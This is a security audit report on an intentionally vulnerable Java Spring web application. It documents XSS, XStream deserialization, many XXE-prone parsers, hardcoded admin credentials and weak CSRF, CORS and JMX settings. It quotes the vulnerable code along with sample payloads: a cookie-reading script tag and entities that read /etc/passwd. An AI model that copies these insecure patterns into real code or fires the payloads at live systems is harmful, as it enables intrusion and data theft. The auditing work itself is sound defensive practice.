## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `reflect` endpoint directly returns the user-controlled `xss` request parameter as the HTTP response body without any encoding or sanitization. Since the response is returned with `@ResponseBody` and no content-type is explicitly set, browsers will interpret the response as HTML. An attacker can craft a URL like `http://localhost:8080/xss/reflect?xss=<script>alert(document.cookie)</script>` to execute arbitrary JavaScript in the victim's browser, leading to session hijacking, data theft, or full account compromise.

### [HIGH] Stored XSS via cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:40-59`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/stored/store` endpoint stores the user-controlled `xss` parameter directly into a cookie without any validation or encoding. The `/stored/show` endpoint then retrieves this cookie value and returns it unescaped in the HTTP response. An attacker can first set a malicious cookie value (e.g., via a crafted request to `/stored/store?xss=<script>alert(1)</script>`), then trick a victim into visiting `/stored/show`. The browser will execute the stored script, enabling persistent XSS attacks that can steal cookies, perform actions on behalf of the user, or deface the page.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The application deserializes attacker-controlled XML from the HTTP request body using XStream. By explicitly adding `AnyTypePermission.ANY`, the code disables all type restrictions, allowing deserialization of arbitrary classes. An attacker can craft a malicious XML payload (e.g., using `javax.script.ScriptEngineManager` or `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) to achieve remote code execution on the server. This is a well-known XStream deserialization vulnerability (CVE-2016-3674, CVE-2017-7957, etc.) that affects all XStream versions when `AnyTypePermission` is enabled. The impact is complete server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `xmlReaderVuln` endpoint parses user-supplied XML without disabling external entities or DTDs. An attacker can submit a crafted XML payload with an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read arbitrary local files, perform SSRF, or cause denial of service (billion laughs). The response does not directly reflect entity content, but the vulnerability is exploitable for blind XXE (e.g., exfiltration via out-of-band HTTP requests) and SSRF.

### [HIGH] XML External Entity (XXE) Injection in SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilderVuln` endpoint parses XML without disabling DTDs or external entities. An attacker can exploit this to read local files, perform SSRF, or trigger denial of service via entity expansion. The JDOM2 `SAXBuilder` defaults to allowing external entities unless explicitly disabled.

### [HIGH] XML External Entity (XXE) Injection in SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReaderVuln` endpoint uses dom4j's `SAXReader` without disabling external entities. An attacker can inject an external entity to read local files, perform SSRF, or cause denial of service. dom4j versions prior to 2.1.1 are vulnerable to XXE by default.

### [HIGH] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserVuln` endpoint creates a `SAXParserFactory` without disabling external entities or DTDs. An attacker can exploit this to read local files, perform SSRF, or cause denial of service via entity expansion.

### [HIGH] XML External Entity (XXE) Injection in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The `DigesterVuln` endpoint uses Apache Commons Digester without disabling external entities. An attacker can inject an external entity to read local files, perform SSRF, or cause denial of service. Digester's default configuration allows external entity resolution.

### [HIGH] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderVuln` endpoint parses XML without disabling external entities or DTDs. An attacker can exploit this to read local files, perform SSRF, or cause denial of service. The parsed node content is reflected in the response, making this a direct file-read XXE vulnerability.

### [HIGH] XML External Entity (XXE) Injection via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderXincludeVuln` endpoint enables XInclude processing without disabling external entities or DTDs. An attacker can use XInclude to include external files (e.g., `<xi:include href="file:///etc/passwd"/>`) and read local files or perform SSRF. The `response` method logs node values, but the vulnerability is exploitable for blind XXE and SSRF.

### [HIGH] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReaderVuln` endpoint obtains an `XMLReader` from a `SAXParser` without disabling external entities or DTDs. An attacker can exploit this to read local files, perform SSRF, or cause denial of service via entity expansion.

### [HIGH] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `DocumentHelper` endpoint uses dom4j's `DocumentHelper.parseText` without disabling external entities. If the dom4j version is below 2.1.1, this is vulnerable to XXE. An attacker can inject an external entity to read local files, perform SSRF, or cause denial of service. The comment in the code acknowledges the vulnerability is fixed only in dom4j 2.1.1+.

### [HIGH] XML External Entity (XXE) Injection via Spring Data ProjectedPayload
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}
```
- **Explanation**: The `xmlbeam/vuln` endpoint uses Spring Data's `@ProjectedPayload` with XMLBeam's `@XBRead` annotation to parse XML payloads. This is vulnerable to CVE-2018-1259, which allows XXE via XMLBeam's XPath evaluation. An attacker can submit a crafted XML payload with external entities to read local files or perform SSRF. The `getUserName()` result is reflected in the response, enabling direct file disclosure.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via Apache POI OOXML file parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application parses an uploaded XLSX file (which is a ZIP archive containing XML files) using Apache POI's `XSSFWorkbook`. The code comment explicitly notes that POI-OOXML versions 3.10 and below are vulnerable to XXE. If the application uses a vulnerable POI version (≤3.10), an attacker can craft a malicious XLSX file containing an XML external entity (XXE) payload in the shared strings or sheet XML. When the file is parsed, the XML parser will resolve the external entity, allowing the attacker to:
  - Read arbitrary local files (e.g., `/etc/passwd`, application config files) and have their contents reflected in the response via cell values.
  - Perform SSRF by referencing internal URLs.
  - Potentially cause denial of service via entity expansion (if using versions ≤3.14).
  
  The vulnerability is directly exploitable by uploading a crafted XLSX file to the `/ooxml/readxlsx` endpoint. The fix is to upgrade to POI-OOXML 3.15 or later, which disables external entity resolution by default.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX Streaming Reader
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application passes an attacker-controlled `MultipartFile` directly to `StreamingReader.builder().open()`. The `xlsx-streamer` library (versions < 2.1.0) processes the XLSX file's internal XML (e.g., `xl/workbook.xml`) without disabling external entity resolution. An attacker can craft a malicious XLSX file containing an XXE payload (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) inside the XML parts. When the file is parsed, the library will resolve the external entity, allowing the attacker to read arbitrary local files (e.g., `/etc/passwd`, application secrets) or perform SSRF by referencing internal URLs. The comment in the code confirms this is a known XXE vulnerability and that the fix is to upgrade to `xlsx-streamer` 2.1.0 or above. The vulnerable code is reachable via the `/xlsx-streamer/readxlsx` POST endpoint.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses hardcoded usernames and passwords (`joychou`/`joychou123` and `admin`/`admin123`) for authentication. These credentials are publicly visible in the source code and can be trivially guessed or extracted by an attacker. An attacker can log in as the `admin` user with full `ADMIN` role privileges, gaining unauthorized access to all authenticated endpoints and potentially performing administrative actions. This is a critical authentication weakness that completely bypasses the intended access control.

### [MEDIUM] CSRF protection can be disabled via configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-33, 53-55`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF protection is controlled by a configuration property `joychou.security.csrf.enabled` that defaults to `false`. If this property is not explicitly set to `true` in the application configuration, CSRF protection is completely disabled. An attacker can then perform state-changing requests (e.g., POST) on behalf of an authenticated user without a CSRF token, leading to unauthorized actions such as account modification or data tampering. The default value of `false` makes this a likely misconfiguration in production.

### [MEDIUM] CORS misconfiguration with credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:96-103`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
ArrayList<String> allowOrigins = new ArrayList<>();
allowOrigins.add("joychou.org");
allowOrigins.add("https://test.joychou.me");
...
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration allows `joychou.org` (without a scheme) and `https://test.joychou.me` with `allowCredentials(true)`. The origin `joychou.org` is missing a protocol, which may cause Spring to treat it as a wildcard or match any subdomain/scheme combination. Additionally, if an attacker can control a subdomain of `joychou.org` or perform DNS rebinding, they could make authenticated cross-origin requests and read responses, leading to data theft or unauthorized actions. The combination of permissive origins with credentials is dangerous.

## src/main/resources/logback-online.xml

### [LOW] JMX configuration exposure allows remote reconfiguration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables JMX-based reconfiguration of Logback at runtime. If the application is exposed to a network where JMX is accessible (e.g., via RMI or other connectors) without proper authentication/authorization, an attacker could connect to the JMX MBean server and modify logging configuration, potentially enabling debug logging to leak sensitive data, redirect logs to attacker-controlled destinations, or cause denial of service by altering appender behavior. This is especially risky in production environments where JMX ports may be inadvertently exposed. The impact is limited to logging configuration manipulation, but it can lead to information disclosure or operational disruption.
